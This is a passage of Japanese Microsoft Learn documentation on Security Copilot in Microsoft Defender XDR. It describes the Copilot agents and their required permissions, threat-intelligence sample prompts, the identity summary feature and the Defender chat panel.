| プラグイン | エージェントは、次のSecurity Copilotプラグインを自動的にアクティブ化します。<br>- [Microsoft Defender XDR](https://learn.microsoft.com/ja-jp/defender-xdr/security-copilot-in-microsoft-365-defender)<br>- [Microsoft Threat Intelligence](https://learn.microsoft.com/ja-jp/defender/threat-intelligence/security-copilot-and-defender-threat-intelligence)<br>- [セキュリティアラートトリアージエージェント](https://learn.microsoft.com/ja-jp/defender-xdr/security-alert-triage-agent) |
| 製品 | - [Security Copilot](https://learn.microsoft.com/ja-jp/copilot/security/get-started-security-copilot)<br>- Office 365 プラン 2 のMicrosoft Defender (電子メールおよびコラボレーション アラートの場合)<br>- クラウドのMicrosoft Defender (クラウド アラートの場合)<br>- Microsoft Defender for IdentityとMicrosoft Defender for Cloud Apps (ID アラートの場合) |
| ロールベースのアクセス制御 | エージェントの設定および管理には[セキュリティ管理者](https://learn.microsoft.com/ja-jp/entra/identity/role-based-access-control/permissions-reference#security-administrator) Microsoft Entra ロールが必要ですセキュリティ アラート トリアージ エージェントと同じアクセス許可を持つユーザーは、エージェントのアクティビティと結果を表示し、エージェントの分類の判定に関するフィードバックを提供できます。 |
| トリガー | ユーザーが報告した電子メール (電子メールとコラボレーション アラートの場合)、クラウド セキュリティ アラート (クラウド アラートの場合)、ID アラートなど、構成されたアラートの種類に対して新しいアラートが検出されると、自動的に実行されます。 |

#### 脅威インテリジェンス報告エージェント

[脅威インテリジェンスブリーフィング エージェント](https://learn.microsoft.com/ja-jp/defender-xdr/threat-intel-briefing-agent-defender)は、セキュリティ運用チームに、カスタマイズされた定期的な脅威インテリジェンスブリーフィングを提供します。 エージェントは、さまざまなソースから関連する脅威インテリジェンス データを自律的に収集して合成し、アナリストが新たな脅威や傾向について情報を得るのに役立つ簡潔で実用的な分析情報を提供します。

| 属性 | 説明 |
| --- | --- |
| ID | 新しいエージェント ID を作成するか、既存のユーザー アカウントに接続する |
| ライセンス | **該当しない** |
| アクセス許可 | **必要な権限:**<br>- Microsoft Defender for Endpoint（エンドポイント用マイクロソフトディフェンダー）<br>- セキュリティ リーダー<br><br>**オプションの権限:**<br>- 露出管理 (読み取り) |
| 製品 | [Security Copilot](https://learn.microsoft.com/ja-jp/copilot/security/get-started-security-copilot) |
| プラグイン | このエージェントを実行するには、次のプラグインが必要です。<br>- Microsoft 脅威インテリジェンス<br>- Microsoft 脅威インテリジェンス エージェント<br><br>次のプラグインは省略可能ですが、出力にさらにコンテキストを追加できます。<br>- Microsoft Defender 外部攻撃面管理 |
| ロールベースのアクセス制御 | エージェントを設定および管理するには、 **セキュリティ管理者** ロールが必要です。脅威インテリジェンス ブリーフィング エージェントと同じアクセス許可を持つユーザーは、エージェントのアクティビティと結果を表示できます。 |
| トリガー | セットアップ時に設定した時間間隔で実行されるか、必要なときに手動で実行されます |

##### エージェント ID の Defender for Endpoint アクセス許可を構成する

[エージェント ID](https://learn.microsoft.com/ja-jp/defender-xdr/threat-intel-briefing-agent-defender#set-up-an-agent-identity-for-the-agent) を使用して脅威インテリジェンス ブリーフィング エージェントを実行する場合は、以下の Defender for Endpoint のロールアクセス許可およびデバイス グループへのアクセス権も構成する必要があります。 これらのアクセス許可がないと、環境に脆弱性が存在する場合でも、露出レポートに "使用できない" と表示されたり、CVEs が 0 個返されたりすることがあります。

**ステップ 1 – エージェントロールの権限を更新する**

1. [Microsoft Defender ポータル](https://security.microsoft.com)にサインインします。
2. **設定**&gt;**エンドポイント**&gt;**アクセス許可**&gt;**ロール** に移動します。
3. Threat Intelligence Briefing Agent に割り当てられているカスタム ロールを特定します。
4. ロールを編集し、次のアクセス許可が有効になっていることを確認します。
    - **アドバンスドハンティング** – 読み取り
    - **脆弱性管理** – 読み取り
    - **マシン構成** – 読み取る
    - **デバイス インベントリ** – 読み取る
5. 更新が行われた場合は、変更を保存します。

**ステップ2 – エージェントにデバイスグループへのアクセスを許可する**

1. Microsoft Defender ポータルで、**設定**&gt;**Endpoints**&gt;**Device Groups に移動します**。
2. 運用エンドポイントを含むデバイス グループごとに、次の手順を実行します。
    1. デバイス グループを開きます。
    2. [ **ユーザー アクセス** ] セクションを選択します。
    3. Threat Intelligence Briefing Agent の ID 情報を追加します。
    4. **読み取り**アクセス権を割り当てる。
3. 変更を保存します。

重要

エージェントを実行する前に、アクセス許可の更新がMicrosoft Defenderサービス間で同期されるまでの時間を許可します。

#### 脅威ハンティングアシスタント

[Threat Hunting Assistant](https://learn.microsoft.com/ja-jp/defender-xdr/advanced-hunting-security-copilot-threat-hunting-assistant)は、自然言語を使って脅威を最初から最後まで調査できることで、脅威ハンティングに革命をもたらします。 KQL クエリを生成するだけでなく、結果を解釈し、分析情報を表示し、完全なハンティング セッションをガイドします。 これらの機能を使用すると、脅威をより迅速かつ正確に、より自信を持って捜索することができます。

[Image: 詳細検索時のCopilotペインのスクリーンショットで、回答がハイライトされています。]

#### セキュリティ アナリスト エージェント

[Security Analyst エージェント](https://learn.microsoft.com/ja-jp/copilot/security/security-analyst-agent)は、セキュリティ データに対してすぐに使用できる分析またはカスタム分析を実行することで、セキュリティ アナリストがリスクをすばやく特定、評価、優先順位付けするのに役立ちます。 エージェントは、アクション可能で優先順位付けされた分析情報、推奨事項、レポートを提供して、上位の脆弱性とリスクを明らかにします。 Microsoft Defender、Sentinel Log Analytics、またはSentinel Data Lakeのデータをサポートし、異常検出、クラスタリング、リスクスコアリング、予測などの複雑な分析タスクをコードやクエリなしで実行できます。

| 属性 | 説明 |
| --- | --- |
| ID | ユーザー ID に関連付けられています。各ユーザーがエージェントを個別に構成する |
| ライセンス | **該当しない** |
| アクセス許可 | 選択したデータソースに応じて、Microsoft Defender XDR、Microsoft Sentinel Log Analytics Workspace、または Microsoft Sentinel Data Lake への読み取りアクセス権 |
| 製品 | - [Security Copilot](https://learn.microsoft.com/ja-jp/copilot/security/get-started-security-copilot)<br>- Microsoft Defender XDR (省略可能なデータ ソース)<br>- Microsoft Sentinel (省略可能なデータ ソース) |
| ロールベースのアクセス制御 | 選択したデータ ソースへの読み取りアクセス権を持つユーザーは、エージェントを構成して使用できます。 |
| トリガー | エージェント チャットでセキュリティ分析プロンプトを入力するか、高度なハンティング クエリ結果から [ **copilot で分析** ] を選択すると、オンデマンドで実行されます |

#### 動的脅威検出エージェント

Defender ポータルの[動的脅威検出エージェント](https://learn.microsoft.com/ja-jp/defender-xdr/dynamic-threat-detection-agent)は、Defender およびMicrosoft Sentinel環境全体で隠された脅威を検出する、常時オンのアダプティブ バックエンド サービスです。 AI を使用して、アラート、イベント、異常、脅威インテリジェンスを関連付けることで、ギャップを特定し、偽陰性を明らかにします。 エージェントがギャップを識別すると、自然言語の説明、 [マップされた MITRE ATT&CK 手法](https://attack.mitre.org/)、調整された修復手順など、アラートの詳細に完全なコンテキストを含む動的アラートが生成されます。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/security-copilot-and-defender-threat-intelligence"} -->
## 脅威インテリジェンスにMicrosoft Security Copilotを使用する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/security-copilot-and-defender-threat-intelligence
- Summary: Microsoft Security Copilotに組み込まれたMicrosoft Threat Intelligence機能について学びましょう。プロンプト、プロンプトブック、Microsoft Threat Intelligenceプラグインなどが含まれます。

Microsoft Security Copilotは、自然言語の copilot エクスペリエンスを提供するクラウドベースの AI プラットフォームです。 インシデント応答、脅威ハンティング、インテリジェンス収集など、さまざまなシナリオでセキュリティ担当者をサポートするのに役立ちます。 実行できる操作の詳細については、「[Microsoft Security Copilotとは」](https://learn.microsoft.com/ja-jp/copilot/security/microsoft-security-copilot)を参照してください。

Security Copilotの顧客は、認証済みのCopilotユーザーごとにMicrosoft脅威インテリジェンスへのアクセスを受けます。 Copilot に確実にアクセスできるようにするには、[購入とライセンスに関するSecurity Copilot情報を](https://learn.microsoft.com/ja-jp/copilot/security/faq-security-copilot)参照してください。

Security Copilotにアクセスできるようになると、この記事で説明する主な機能は、Security Copilot ポータルまたは[Microsoft Defender ポータル](https://learn.microsoft.com/ja-jp/defender-xdr/defender-threat-intelligence#use-microsoft-copilot-in-defender-for-threat-intelligence)でアクセスできるようになります。

### 開始する前に知っておくべきこと

Security Copilotを初めて使用する場合は、次の記事を読んで理解しておく必要があります。

- [Microsoft Security Copilot とは](https://learn.microsoft.com/ja-jp/copilot/security/microsoft-security-copilot)
- [Microsoft Security Copilot のエクスペリエンス](https://learn.microsoft.com/ja-jp/copilot/security/experiences-security-copilot)
- [Microsoft Security Copilot の使用を開始する](https://learn.microsoft.com/ja-jp/copilot/security/get-started-security-copilot)
- [Microsoft Security Copilotでの認証を理解する](https://learn.microsoft.com/ja-jp/copilot/security/authentication)
- [Microsoft Security Copilot でのプロンプト作成](https://learn.microsoft.com/ja-jp/copilot/security/prompting-security-copilot)

### Security CopilotとMicrosoft Threat Intelligenceの統合

Security Copilotは、脅威アクター、侵害指標(IOC)、ツール、脆弱性に関する情報、さらにMicrosoft Threat Intelligenceによるコンテキスト脅威インテリジェンスを提供します。 プロンプトとプロンプトブックを使用して、インシデントを調査したり、脅威インテリジェンス情報を使用してハンティング フローを強化したり、組織やグローバルな脅威の状況に関するより多くの知識を得ることができます。

- プロンプトは明確かつ具体的なものを使用します。 プロンプトに特定の脅威アクター名または IOC を含めると、より良い結果が得られる可能性があります。 また、次のような**脅威インテリジェンス**をプロンプトに追加する場合にも役立ちます。

    - Aqua Blizzard の脅威インテリジェンス データを表示します。
    - "malicious.com" の脅威インテリジェンス データを要約します。
- インシデントを参照する場合は具体的に指定します (例: "インシデント ID 15324")。
- さまざまなプロンプトとバリエーションを試して、ユース ケースに最適なものを確認します。 チャット AI モデルにはさまざまなものがあるため、受け取った結果に基づいてプロンプトを繰り返し調整します。
- Copilot はプロンプト セッションを保存します。 前のセッションを表示するには、[[ホーム\] メニュー](https://learn.microsoft.com/ja-jp/copilot/security/navigating-security-copilot#home-menu) Security Copilot [**マイ セッション**] に移動します。

    [Image: [マイ セッション] が強調表示されているMicrosoft Security Copilot [ホーム] メニューを示すスクリーンショット。]

    Note

    ピン留め機能や共有機能を含む Copilot の解説については、「[Microsoft Security Copilot を操作する](https://learn.microsoft.com/ja-jp/copilot/security/navigating-security-copilot)」を参照してください。

[有効なプロンプトの作成に関する詳細情報](https://learn.microsoft.com/ja-jp/copilot/security/prompting-tips)

### 主要な機能

Security Copilotを使用すると、セキュリティ チームは脅威インテリジェンス情報をすぐに理解し、優先順位を付け、アクションを実行できます。

脅威アクター、攻撃キャンペーン、その他の脅威インテリジェンスについて質問すると、Copilotは脅威分析レポート、インテルプロファイルや記事、その他のMicrosoft脅威インテリジェンス関連コンテンツに基づいて回答を生成します。

Defender ポータルで使用できる組み込みプロンプトのいずれかを選択して、次の操作を実行することもできます。

- 組織に関連する最新の脅威**を要約してください**。
- 環境の最も高い曝露レベルに基づいて、どの脅威に重点を置くかを**優先してください**。
- 特定の業界を標的にしている脅威アクターについて**質問してください**。

[脅威インテリジェンスに対する Defender での Copilot の詳しい使用方法](https://learn.microsoft.com/ja-jp/defender-xdr/defender-threat-intelligence#use-microsoft-copilot-in-defender-for-threat-intelligence)を知る

### Security Copilot連携をオンにしてください

1. [Microsoft Security Copilot](https://go.microsoft.com/fwlink/?linkid=2247989) に移動し、資格情報でサインインします。
2. Microsoft Threat Intelligence プラグインがオンになっていることを確認します。 プロンプト バーで、[ **ソース** ] アイコンを選択します。

    [Image: [ソース] アイコンが強調表示されているMicrosoft Security Copilotのプロンプト バーのスクリーンショット。]

    表示される [ **ソースの管理** ] ポップアップ ウィンドウの [ **プラグイン**] で、[ **Microsoft 脅威インテリジェンス** ] トグルがオンになっていることを確認し、ウィンドウを閉じます。

    [Image: Microsoft Threat Intelligence プラグインが強調表示されている [プラグインの管理] ポップアップ ウィンドウのスクリーンショット。]

    Note

    一部のロールでは、Microsoft Threat Intelligence などのプラグインのトグルをオンまたはオフにすることができます。 詳細については、「[Microsoft Security Copilotでプラグインを管理する」を参照してください](https://learn.microsoft.com/ja-jp/copilot/security/manage-plugins)。
3. プロンプト バーにプロンプトを入力します。

#### 組み込みのシステム機能

Security Copilot には、有効になっているさまざまなプラグインからデータを取得できるシステム機能が組み込まれています。

Microsoft Threat Intelligenceの組み込みシステム機能一覧を見るには:

1. プロンプト バーで、[プロンプト] アイコン **を** 選択します。

    [Image: プロンプト アイコンが強調表示されているMicrosoft Security Copilotのプロンプト バーのスクリーンショット。]
2. [ **すべてのシステム機能を表示]** を選択します。 *Microsoft脅威インテリジェン*スのセクションには、利用可能なすべての機能が一覧化されています。

Copilotには、Microsoft Threat Intelligenceからの情報も提供される以下のプロンプトブックがあります:

- [**外部脅威記事の影響をチェック**](https://learn.microsoft.com/ja-jp/copilot/security/using-promptbooks#check-impact-of-an-external-threat-article) する – 外部または第三者の記事を分析し、関連するIOCを抽出し、インテリジェンスを要約し、ハンティングクエリを生成することで、記事で報告された脅威が組織に与える潜在的影響を評価できます。
- [**脅威アクター プロファイル**](https://learn.microsoft.com/ja-jp/copilot/security/using-promptbooks#threat-actor-profile) – 既知の脅威アクターをプロファイリングするレポートを生成します。これには、一般的なツールや戦術から防御するための提案が含まれます。
- [**MDTI記事に基づくThreat Intelligence 360レポート**](https://learn.microsoft.com/ja-jp/copilot/security/using-promptbooks#threat-intelligence-360-report-based-on-mdti-article) – Microsoft Threat Intelligenceの記事を分析し、関連するIOCを抽出し、インテリジェンスを要約し、ハンティングクエリを生成することで、記事で報告された脅威が組織に与える潜在的影響を評価できます。
- [**脆弱性への影響評価**](https://learn.microsoft.com/ja-jp/copilot/security/using-promptbooks#vulnerability-impact-assessment) – 既知の脆弱性のインテリジェンスをまとめたレポートを生成します。これには、それに対処する手順が含まれます。

これらのプロンプトブックを表示するには、プロンプト バーで [**プロンプト**] アイコンを選択し、[**すべてのプロンプトブックを表示**] を選択します。

### Microsoft Threat Intelligence のサンプル プロンプト

Microsoft Threat Intelligenceから情報を得るために、多くのプロンプトを使うことができます。 このセクションでは、いくつかのアイデアと例を紹介します。

#### 脅威インテリジェンスの傾向に関する一般的な情報

脅威に関する記事や脅威アクターから脅威インテリジェンスを取得します。

**サンプル プロンプト**:

- 最近の脅威インテリジェンスを要約します。
- 脅威に関する最新の記事を表示します。
- 過去 6 か月間のランサムウェア関連の脅威の記事を取得します。

#### 脅威アクターのマッピングとインフラストラクチャ

脅威アクター、およびそれらに関連する戦術、技術、手順（TTP）、支援国家、業種、IOC に関する情報を確認できます。

**サンプル プロンプト**:

- Silk Typhoon について詳しく教えてください。
- Silk Typhoon に関連する IOC を共有します。
- Silk Typhoon に関連する TTP を共有します。
- ロシアに関連する脅威アクターを共有します。

#### CVE別の脆弱性データ

Microsoft Threat Intelligenceの記事、[脅威分析レポート](https://learn.microsoft.com/ja-jp/defender-xdr/threat-analytics)、[Microsoft Defender 脆弱性の管理](https://learn.microsoft.com/ja-jp/defender-vulnerability-management/defender-vulnerability-management)のデータから得られる共通脆弱性および曝露(CVE)に関する文脈情報と脅威インテリジェンスを入手してください。[Microsoft Defender 外部攻撃面管理](https://learn.microsoft.com/ja-jp/azure/external-attack-surface-management/overview)。

**サンプル プロンプト**:

- 脆弱性 CVE-2021-44228 の影響を受けやすいテクノロジを共有します。
- 脆弱性 CVE-2021-44228 を要約します。
- 最新の CVE を表示します。
- CVE-2021-44228 に関連する脅威アクターを表示します。
- CVE-2021-44228 に関連する脅威の記事を表示します。

#### 脅威インテリジェンスに関連するインジケーター データ

Microsoft Threat Intelligenceで利用可能な多数の[データセット](https://learn.microsoft.com/ja-jp/defender-xdr/entity-page-threat-intelligence)(評判スコア、WHOIS情報、ドメイン名システム(DNS)、ホストペア、証明書など)に基づいて、インジケーター(IPアドレス、ドメイン、ファイルハッシュなど)の詳細情報を取得できます。

**サンプル プロンプト**:

- &gt;ドメイン名について教えてくださいか?
- &gt;ドメイン名に関連するインジケーターを表示して。
- *&lt;ドメイン名&gt;*のすべての解像度を表示します。
- &gt;ドメイン名に関連するホストペアを表示してください。
- ホスト *ホスト名&lt;&gt;*の評判を表示します。
- IP アドレス *&lt;IP アドレス&gt;*のすべての解像度を表示します。
- &gt;IP アドレスで開いているサービスを表示します。

#### マルウェア情報

Microsoft セキュリティ インテリジェンス[脅威百科事典](https://www.microsoft.com/en-us/wdsi/threats/threat-search)から派生した特定のマルウェア検出に関する詳細情報を取得します。

**サンプル プロンプト**:

- Ransom:Win32/WannaCrypt について何を教えてもらえますか。

### フィードバックの提供

Security CopilotにおけるMicrosoft Threat Intelligence統合に関する皆様のフィードバックは開発に役立ちます。 フィードバックを提供するには、Copilot で、完了した各プロンプトの下部にある [ **この応答の方法** ] を選択し、次のいずれかのオプションを選択します。

- **正しいように見える** - 評価に基づき、結果が正確である場合は、このボタンを選択します。
- **改善が必要** - 評価に基づき、結果の詳細が正しくないか不完全な場合は、このボタンを選択ます。
- **不適切** - 疑わしい、あいまい、または害を及ぼす可能性のある情報が結果に含まれている場合は、このボタンを選択します。

フィードバック ボタンごとに、表示される次のダイアログ ボックスで詳細情報を提供できます。 可能な限り、また結果が [**改善が必要**] の場合は、結果の改善のために何ができるのかの短い説明を入力してください。 もし脅威インテリジェンスに特化したプロンプトを入力し、結果が関連しない場合は、その情報を含めてください。

### Security Copilot のプライバシーとデータのセキュリティ

Security Copilotと連携してMicrosoft Threat Intelligenceのデータを取得すると、CopilotはそのデータをMicrosoft Threat Intelligenceから取得します。 プロンプト、取得されたデータ、およびプロンプト結果に表示される出力は、Copilot サービス内で処理され、保存されます。 [Microsoft Security Copilotのプライバシーとデータ セキュリティの詳細](https://learn.microsoft.com/ja-jp/copilot/security/privacy-data-security)
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/security-copilot-defender-identity-summary"} -->
## Microsoft DefenderのMicrosoft Copilotを使用して ID 情報を要約する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/security-copilot-defender-identity-summary
- Summary: ID 情報を Microsoft Copilot でMicrosoft Defenderにまとめ、ID を調査します。

ユーザーを調査しているセキュリティ運用チームは、[Microsoft DefenderのMicrosoft Security Copilot](https://learn.microsoft.com/ja-jp/security-copilot/microsoft-security-copilot)の ID 概要機能を使用して、ID 情報を簡単に理解できます。 生成型 AI を使用し、Microsoft Defender for Identityの力を活用することで、Copilot はorganization内の ID に関するコンテキスト分析情報を作成し、アナリストが重要なデータをすばやく理解して調査を高速化できるようにします。

ID サマリー機能を使用すると、アナリストは、疑わしい ID または危険な ID 関連の変更と、organizationに悪影響を与える可能性があるアクションをすぐに特定できます。 この概要には、ID に影響を与える可能性のある構成ミスも含まれています。 Copilot は自然言語を使用して、アナリストがインシデント調査アクティビティで使用できる明確で実用的なユーザー情報を提供します。 この機能は現在、ユーザーに焦点を当て、次のイテレーションにサービス アカウントを含めます。

このガイドでは、生成された結果に関するフィードバックを提供する方法など、ID の概要機能とそのしくみについて説明します。

### 始める前に知っておくこと

Security Copilotを初めて使用する場合は、次の記事を読んで理解する必要があります。

- [Security Copilot とは](https://learn.microsoft.com/ja-jp/security-copilot/microsoft-security-copilot)
- [Security Copilot の使用体験](https://learn.microsoft.com/ja-jp/security-copilot/experiences-security-copilot)
- [Security Copilot の使用を開始する](https://learn.microsoft.com/ja-jp/security-copilot/get-started-security-copilot)
- [Security Copilotでの認証について](https://learn.microsoft.com/ja-jp/security-copilot/authentication)
- [Security Copilotでのプロンプト](https://learn.microsoft.com/ja-jp/security-copilot/prompting-security-copilot)

ID サマリー機能を使用すると、アナリストは、疑わしい ID または危険な ID 関連の変更と、organizationに悪影響を与える可能性があるアクションをすぐに特定できます。 この概要には、ID に影響を与える可能性のある構成ミスも含まれています。 Copilot は自然言語を使用して、アナリストがインシデント調査アクティビティで使用できる明確で実用的なユーザー情報を提供します。 この機能は現在、ユーザーに焦点を当て、次のイテレーションにサービス アカウントを含めます。

### Microsoft DefenderでのSecurity Copilot統合

ID の概要機能は、Security Copilotへのアクセスをプロビジョニングした顧客向けのMicrosoft Defender ポータルで使用できます。

Security Copilotスタンドアロン ポータルにアクセスするユーザーは、Microsoft Defender XDR プラグインを使用してこの機能を使用できます。 [Security Copilotにプレインストールされているプラグインの](https://learn.microsoft.com/ja-jp/security-copilot/manage-plugins#preinstalled-plugins)詳細を確認してください。

### 主な機能

ID の概要には、ID に関する次のような重要な情報が含まれています。

- ユーザー アカウントが作成される日付、およびユーザー アカウントの重要度が高い、中、または低いかどうか
- サインインの場所、サインイン頻度、またはサインイン試行の失敗頻度に関連する異常な動作パターン
- 部署と役職を含むユーザーの現在の役割、および不一致を明らかにするために、ユーザーの役職名と部署と照らして注目すべき役割の変更があるかどうか
- 過去 30 日間にデバイスがユーザーに関連付けられているかどうかにかかわらず、ユーザーのデバイスへの最後のサインインに関するデータ
- 使用される認証方法とアプリケーション
- Microsoft Entra IDに基づくユーザーに関連するリスク
- ユーザーの役職や連絡先情報、部署、マネージャーの連絡先情報などの一般的な情報

ID の概要機能には、次の方法でアクセスできます。

- インシデント ページからインシデント グラフで ID を選択し、(1) [ **ユーザーの詳細**] を選択します。 ユーザーの詳細ウィンドウで、(2) [集計] を選択 **します**。 結果は Copilot サイド パネルに表示されます。

    [Image: ユーザーの詳細ウィンドウの [集計] オプションを示すスクリーンショット。]
- または、ユーザーの詳細ウィンドウの下部にある [ **ユーザー ページに移動** ] を選択して、ユーザー ページを開くことができます。 Copilot によって ID の概要が自動的に生成され、ユーザー ページを開くとサイド パネルが表示されます。
- インシデントの [ **資産** ] タブでユーザーを選択して、ID の概要機能にアクセスすることもできます。 [ユーザーの詳細] ウィンドウで [ **集計** ] を選択して、ID の概要を生成します。

    [Image: [資産] タブとユーザー アカウントが強調表示されているスクリーンショット。]
- アラート ページで、ユーザーを選択し、ユーザーの詳細ウィンドウで **[集計** ] を選択して ID の概要を生成します。
- 高度なハンティング ページでは、結果テーブルでユーザーを選択し、ユーザー ページへのリンクを選択することで、ID の概要機能にアクセスできます。 Copilot によって ID の概要が自動的に生成され、ユーザー ページを開くとサイド パネルが表示されます。
- メイン メニューから、[ **資産] &gt; [ID]** に移動します。 一覧からユーザー名を選択し、[ **ユーザー ページの表示** ] を選択してユーザー ページを開きます。 Copilot によって ID の概要が自動的に生成され、ユーザー ページを開くとサイド パネルが表示されます。

    [Image: ID 内のユーザー名検索で [ユーザー ページの表示] オプションを強調表示しているスクリーンショット。]
- Microsoft Defender ポータルの**検索ボックス**にユーザー名を入力し、検索結果からユーザー名を選択します。 ユーザーの詳細サイド パネルで、[ **集計** ] を選択して ID の概要を生成します。

本人確認の概要結果を確認します。 ID の概要カードの上にある [その他のアクション] 省略記号 (...) を選択して、結果をクリップボードにコピーしたり、結果を再生成したり、Security Copilotを開いたりすることができます。 Security Copilot ポータルでプロンプトやその他のプラグインを使用して、ID の調査を拡張できます。

### サンプル ID の概要プロンプト

Security Copilot スタンドアロン ポータルでは、次のプロンプトを使用して ID の概要を生成できます。

- *最後の {time frame} で、このユーザーの Defender の概要を表示します。*

ヒント

Security Copilot ポータルでユーザーを調査する場合、ID の概要機能によって結果が確実に得られるように、プロンプトに ***Defender*** という単語を含めることをお勧めします。 調査期間には最大 120 日を指定できます。既定値は 30 日で、指定しない場合は 30 日です。

### フィードバックの提供

Microsoft では、機能の継続的な改善に不可欠であるため、Copilot にフィードバックを提供することを強くお勧めします。 フィードバックを提供するには、Copilot サイド パネルの下部に移動し、 [Image: フィードバック アイコン [Defender カードの Copilot のフィードバック アイコンのスクリーンショット]] を選択します。

[Image: フィードバックを共有できる [フィードバック] テキスト ボックスを示すスクリーンショット。]

専用のテキスト ボックスに入力して、自分の考え、経験、要求を共有します。 Microsoft はフィードバックを重視し、Copilot のパフォーマンスとユーザー エクスペリエンスを向上させる取り組みを真剣に受け止めています。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/security-copilot-in-microsoft-365-defender"} -->
## Microsoft DefenderでのMicrosoft Security Copilotとチャット - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/security-copilot-in-microsoft-365-defender
- Summary: Microsoft DefenderのMicrosoft Security Copilot機能について説明します。 自然言語を使用して、脅威の調査、スクリプトの分析、AI を利用したインシデントの概要の取得を行います。

この記事では、主要な機能、アクセス手順、詳細なガイダンスへのリンクなど、Microsoft DefenderのMicrosoft Security Copilotの概要について説明します。

注:

Microsoft Defender XDR は、Microsoft Defender for Endpoint、Microsoft Defender for Identity、Microsoft Defender for Office 365、Microsoft Defender for Cloud Apps、Microsoft Defender for Vulnerability Management 向けに、統合された XDR エクスペリエンスを提供します。 この侵害前および侵害後の防御スイートの詳細については、「[Microsoft Defender XDRとは」を参照してください。](https://learn.microsoft.com/ja-jp/defender-xdr/microsoft-365-defender)

### Security Copilotの前提条件

Security Copilotを初めて使用する場合は、次の記事を読んで理解する必要があります。

- [Security Copilot とは](https://learn.microsoft.com/ja-jp/security-copilot/microsoft-security-copilot)
- [Security Copilot の使用体験](https://learn.microsoft.com/ja-jp/security-copilot/experiences-security-copilot)
- [Security Copilot の使用を開始する](https://learn.microsoft.com/ja-jp/security-copilot/get-started-security-copilot)
- [Security Copilotでの認証について](https://learn.microsoft.com/ja-jp/security-copilot/authentication)
- [Security Copilotでのプロンプト](https://learn.microsoft.com/ja-jp/security-copilot/prompting-security-copilot)
- [Microsoft DefenderでのMicrosoft Copilotのアプリケーション カード](https://learn.microsoft.com/ja-jp/defender-xdr/application-card-copilot-defender)

### Microsoft DefenderでのMicrosoft Security Copilot統合

[Microsoft Security Copilot](https://learn.microsoft.com/ja-jp/security-copilot/microsoft-security-copilot)は、AI と人間の専門知識の力を組み合わせて、セキュリティ チームが攻撃に迅速かつ効果的に対応できるようにします。 Defender の Copilot は、Security Copilotへのアクセスをプロビジョニングしたユーザーが利用できます。 Copilot には、次の 2 つの方法でアクセスできます。

- Security Copilotは、Microsoft Defender ポータルに埋め込まれており、セキュリティ チームにインシデントの調査と対応、脅威の捜索、関連する脅威インテリジェンスによるorganizationの保護のための強化された機能を提供します。
- Defender チャット エクスペリエンス (プレビュー) は、Microsoft Defenderに組み込まれたオープン プロンプト チャット アシスタントです。 SOC アナリストは、複数の画面を移動したり複雑なクエリを記述したりする必要なく、脅威の調査、インシデントの調査、プレーンな言語でのセキュリティの質問への回答に役立ちます。

Defender の Copilot は [、Microsoft の AI 原則](https://www.microsoft.com/ai/responsible-ai)を使用して動作します。 詳細については、[Microsoft Defenderの「アプリケーション カード for Microsoft Copilot」を](https://learn.microsoft.com/ja-jp/defender-xdr/application-card-copilot-defender)参照してください。

## [Defender チャット エクスペリエンス (プレビュー)](#tab/defender-chat)
### 概要

Defender ポータルのどこからでも Defender チャット エクスペリエンスを開くには、上部のナビゲーション バーの **[Copilot** ] ボタンを選択します。 チャットパネルは画面の右側からスライドして開き、作業を続けながらコンテキストを維持できます。 ようこそ画面が表示され、挨拶と最初の質問を入力するための入力欄が表示されます。

[Image: Defender チャットのウェルカム画面と右上隅で選択されている Copilot アイコンのスクリーンショット。]

パネルを閉じるには、ヘッダーで **[閉じる** ] を選択するか、Copilot ボタンをもう一度選択します。 会話は保持され、パネルを再度開き、中断した場所を選択できます。

### ページ コンテキストの認識

Defender チャットは、Defender ポータルで現在表示されているページに基づいて応答し、そのコンテキストに基づいて質問に回答できます。

" *この* インシデントに関与しているユーザーはどれですか" などの質問をした場合、チャットでは、ID や名前を指定することなく、現在のページに基づいて参照しているインシデント、アラート、デバイス、またはエンティティが理解されます。

### チャット会話機能

#### 双方向の会話

チャットは会話の完全なコンテキストを記憶しているため、フォローアップの質問を自然に行うことができます。 たとえば、まず *過去 1 週間の高重大度のインシデントを表示して* と入力し、その後で *最初のものについて詳しく教えて* と続けると、チャットはその意味を理解します。

#### ステップ バイ ステップ プラン

複雑な要求または複数ステップの要求の場合、チャットは最初に、実行する予定の手順を示す提案された計画を提示する可能性があります。 アクションを実行する前に、プランを承認または拒否できます。 これにより、特に複数のデータ参照を必要とする調査を制御できます。

たとえば、 *インシデント 12345 を調査し、重要な結果を要約*すると、チャットで次のプランが提案される場合があります。

1. インシデントの詳細を取得する
2. 関連するアラートを取得する
3. 証拠と影響を受けたエンティティを収集する
4. 結果の要約

プランを承認すると、チャットは各ステップを実行し、その進行状況をリアルタイムで表示します。

#### 質問の明確化

要求があいまいな場合、チャットは明確な質問をし、適切な回答をより速く得るのに役立つクイック選択オプション (最大 4 つの提案) を提供する可能性があります。 オプションを選択するか、独自の応答を入力します。

#### 会話の履歴

会話は自動的に保存されます。 チャットの左側にある [会話] パネルを使用して、次の操作を行います。

- 前の会話を再開する
- 新しいセッションを開始する
- 会話を削除する
- すべての会話をクリアする

注:

- 会話は、デバイス間で同期されたり、他のユーザーと共有されたりすることはありません。 最後の 10 個の会話は、ブラウザーにローカルに保存されます。

#### レスポンスを扱う

応答は、読みやすくするために、構造化テーブル、箇条書き、セクション ヘッダーで書式設定されます。 次の操作を行うことができます:

- 応答をコピーする: 任意のメッセージの *コピー* アイコンを選択して、クリップボードにコピーします
- テーブルのエクスポート: 任意のテーブルで *[エクスポート]* を選択して Excel にエクスポートし、詳細な分析を行います
- 生成を停止する: 時間がかかりすぎている応答や意図しない方向に進んでいる応答を中断するには、*Stop* を選択します
- 再試行: 問題が発生した場合は、[ *再試行* ] を選択して応答を再試行します

## [Defender に埋め込まれた Copilot スキル](#tab/copilot-in-defender)
### 主な機能

- 会話とステアリングを可能にする埋め込みチャット機能
- インシデント、アラート、ID、デバイス、IP、証拠に関するコンテキスト対応の回答
- 明確化のためのフォローアップの質問

#### エキスパートのようにインシデントを調査して対応する

